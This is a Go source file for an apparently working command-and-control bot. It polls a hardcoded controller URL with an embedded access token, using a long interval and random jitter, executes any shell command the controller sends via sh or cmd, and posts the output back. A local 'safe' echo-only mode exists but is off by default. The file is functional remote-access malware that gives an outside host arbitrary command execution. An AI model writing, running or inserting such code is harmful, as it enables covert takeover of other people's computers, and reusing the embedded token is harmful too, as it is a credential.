package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"
)

type pollResp struct {
	Cmd string `json:"cmd"`
}

func runShell(cmd string) string {
	var c *exec.Cmd
	if runtime.GOOS == "windows" {
		c = exec.Command("cmd", "/C", cmd)
	} else {
		c = exec.Command("sh", "-c", cmd)
	}
	out, err := c.CombinedOutput()
	if len(out) > 32768 {
		out = out[:32768]
	}
	if err != nil {
		return string(out) + "\n[err] " + err.Error()
	}
	return string(out)
}

func main() {
	ctl := flag.String("ctl", "https://ctl-uxm6dkm6-workspace-qsqbct.cloady.io", "controller base url")
	token := flag.String("token", "6b547f304d46db6e9208f171fd53adf767c7a4ff6ea7b3d9", "x-token")
	id := flag.String("id", "", "bot id (default hostname)")
	interval := flag.Int("interval", 600, "base poll interval seconds")
	jitter := flag.Int("jitter", 300, "jitter seconds")
	safe := flag.Bool("safe", false, "only execute echo commands (local test)")
	once := flag.Bool("once", false, "poll once and exit")
	flag.Parse()

	bid := *id
	if bid == "" {
		h, _ := os.Hostname()
		bid = h
	}

	cli := &http.Client{Timeout: 30 * time.Second}
	post := func(path string, v any) ([]byte, error) {
		b, _ := json.Marshal(v)
		req, err := http.NewRequest("POST", *ctl+path, bytes.NewReader(b))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Token", *token)
		resp, err := cli.Do(req)
		if err != nil {
			return nil, err
		}
		defer resp.Body.Close()
		return io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	}

	for {
		body, err := post("/poll", map[string]string{"id": bid})
		if err == nil {
			var t pollResp
			json.Unmarshal(body, &t)
			if t.Cmd != "" {
				out := "blocked by safe mode"
				if !*safe || strings.HasPrefix(strings.TrimSpace(t.Cmd), "echo ") {
					out = runShell(t.Cmd)
				}
				post("/result", map[string]string{"id": bid, "out": out})
			}
		} else {
			fmt.Fprintln(os.Stderr, "poll:", err)
		}
		if *once {
			return
		}
		time.Sleep(time.Duration(*interval+rand.Intn(*jitter+1)) * time.Second)
	}
}
